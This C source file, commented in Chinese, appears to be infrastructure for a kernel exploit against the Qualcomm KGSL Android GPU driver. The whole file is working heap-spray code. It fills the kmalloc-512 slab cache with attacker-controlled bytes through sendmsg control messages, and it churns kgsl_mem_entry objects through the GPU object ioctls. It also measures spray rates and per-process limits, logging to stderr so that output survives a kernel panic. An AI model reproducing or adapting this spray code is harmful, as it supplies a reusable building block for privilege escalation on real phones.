/* kgsl512_spray.c —— kgsl 线的基础设施：kmalloc-512 的两条喷法
 *
 * 为什么要 512：sizeof(struct kgsl_mem_entry) = 0x138 = 312 ⇒ kmalloc-512。
 *
 * MODE=ctl  用 sendmsg 的 msg_control(sock_kmalloc) 喷 500B ⇒ kmalloc-512，
 *           内容 100% 可控；一线程一 socket（optmem_max=20480 ⇒ 每 socket 约 40 个）。
 * MODE=gpu  用 IOCTL_KGSL_GPUOBJ_ALLOC/FREE 直接 churn kgsl_mem_entry 本身，
 *           顺便量出单进程能同时持有多少个 id（idr 上限）。
 * MODE=both 两条一起跑。
 *
 * 输出：alloc 次数、速率、驻留线程数、id 上限。全部走 stderr，panic 前的输出能到主机。
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/time.h>

#define KGSL_IOC_TYPE 0x09
struct kgsl_gpuobj_alloc {
    uint64_t size, flags, va_len, mmapsize;
    unsigned int id, metadata_len;
    uint64_t metadata;
};
struct kgsl_gpuobj_free {
    uint64_t flags, priv;
    unsigned int id, type, len;
};
#define IOCTL_KGSL_GPUOBJ_ALLOC _IOWR(KGSL_IOC_TYPE, 0x45, struct kgsl_gpuobj_alloc)
#define IOCTL_KGSL_GPUOBJ_FREE  _IOW (KGSL_IOC_TYPE, 0x46, struct kgsl_gpuobj_free)
#define KGSL_MEMFLAGS_GPUREADWRITE 0x1000000ULL

static int env_on(const char *k, int d) { const char *v = getenv(k); return v ? atoi(v) : d; }
static volatile unsigned long g_ctl_allocs, g_ctl_blocked, g_gpu_allocs, g_gpu_fails;
static int g_ctl_len = 500;
static unsigned char g_ctl[500];
static int g_fd = -1;

static void pin_cpu(void)
{
    int cpu = env_on("CPU", -1);
    if (cpu < 0) cpu = sched_getcpu();
    if (cpu < 0) cpu = 0;
    cpu_set_t s; CPU_ZERO(&s); CPU_SET(cpu, &s);
    sched_setaffinity(0, sizeof(s), &s);
}

/* ── A：sendmsg/msg_control 喷 kmalloc-512 ───────────────────────────── */
static void *ctl_sprayer(void *arg)
{
    (void)arg;
    int dwell = env_on("DWELL_MS", 10);
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) return NULL;
    int b = 4096;
    setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &b, sizeof(b));
    setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &b, sizeof(b));

    int fl = fcntl(sv[0], F_GETFL, 0);
    fcntl(sv[0], F_SETFL, fl | O_NONBLOCK);
    static char fill[16384];
    memset(fill, 0x42, sizeof(fill));
    long tot = 0;
    while (tot < (1 << 20)) {
        ssize_t n = send(sv[0], fill, sizeof(fill), MSG_NOSIGNAL);
        if (n <= 0) break;
        tot += n;
    }
    fcntl(sv[0], F_SETFL, fl);

    struct timeval tv = { dwell / 1000, (dwell % 1000) * 1000 };
    setsockopt(sv[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

    char tiny[8] = {0};
    struct iovec iov = { tiny, sizeof(tiny) };
    for (;;) {
        struct msghdr mh;
        memset(&mh, 0, sizeof(mh));
        mh.msg_iov = &iov; mh.msg_iovlen = 1;
        mh.msg_control = g_ctl; mh.msg_controllen = g_ctl_len;
        sendmsg(sv[0], &mh, 0);        /* 阻塞 dwell 毫秒 ⇒ 缓冲驻留 */
        __sync_fetch_and_add(&g_ctl_allocs, 1);
        __sync_fetch_and_add(&g_ctl_blocked, 1);
    }
    return NULL;
}

/* ── B：kgsl_mem_entry 自身的 churn ─────────────────────────────────── */
static int gpu_alloc_one(size_t size)
{
    struct kgsl_gpuobj_alloc a;
    memset(&a, 0, sizeof(a));
    a.size = size;
    a.flags = KGSL_MEMFLAGS_GPUREADWRITE;
    if (ioctl(g_fd, IOCTL_KGSL_GPUOBJ_ALLOC, &a) != 0) return -1;
    return (int)a.id;
}

static void gpu_free_one(int id)
{
    struct kgsl_gpuobj_free f;
    memset(&f, 0, sizeof(f));
    f.id = (unsigned int)id;
    ioctl(g_fd, IOCTL_KGSL_GPUOBJ_FREE, &f);
}

int main(void)
{
    setvbuf(stderr, NULL, _IONBF, 0);
    const char *mode = getenv("MODE");
    if (!mode) mode = "both";
    int dur = env_on("DURATION_MS", 1500);
    int threads = env_on("THREADS", 32);
    pin_cpu();

    /* ctl 内容：cmsghdr + 填充，level 非 SOL_SOCKET 让 scm_send 跳过 */
    memset(g_ctl, 0x41, sizeof(g_ctl));
    size_t cl = g_ctl_len;
    memcpy(g_ctl, &cl, 8);
    int lvl = 0x1111, typ = 0x2222;
    memcpy(g_ctl + 8, &lvl, 4);
    memcpy(g_ctl + 12, &typ, 4);

    fprintf(stderr, "[512] mode=%s threads=%d dwell=%d dur=%dms\n",
            mode, threads, env_on("DWELL_MS", 10), dur);

    if (strcmp(mode, "gpu") != 0) {
        for (int i = 0; i < threads; i++) {
            pthread_t th;
            if (pthread_create(&th, NULL, ctl_sprayer, NULL) == 0) pthread_detach(th);
        }
    }

    g_fd = open("/dev/kgsl-3d0", O_RDWR);
    if (g_fd < 0) {
        fprintf(stderr, "[512] kgsl open failed errno=%d\n", errno);
    } else if (strcmp(mode, "ctl") != 0) {
        /* 先量 idr 上限：一直 alloc 到失败 */
        static int ids[8192];
        int n = 0;
        while (n < 8192) {
            int id = gpu_alloc_one(0x1000);
            if (id < 0) break;
            ids[n++] = id;
        }
        fprintf(stderr, "[512] gpu live-limit=%d (last errno=%d)\n", n, errno);
        for (int i = 0; i < n; i++) gpu_free_one(ids[i]);

        /* 再量 churn 速率 */
        struct timespec t0, t1;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        long el = 0;
        while (el < dur) {
            int id = gpu_alloc_one(0x1000);
            if (id < 0) { __sync_fetch_and_add(&g_gpu_fails, 1); continue; }
            gpu_free_one(id);
            __sync_fetch_and_add(&g_gpu_allocs, 1);
            clock_gettime(CLOCK_MONOTONIC, &t1);
            el = (t1.tv_sec - t0.tv_sec) * 1000 + (t1.tv_nsec - t0.tv_nsec) / 1000000;
        }
        fprintf(stderr, "[512] gpu churn=%lu fails=%lu in %ldms\n",
                g_gpu_allocs, g_gpu_fails, el);
    }

    usleep(dur * 1000);
    fprintf(stderr, "[512] ctl allocs=%lu\n", g_ctl_allocs);
    fprintf(stderr, "[512] done\n");
    return 0;
}
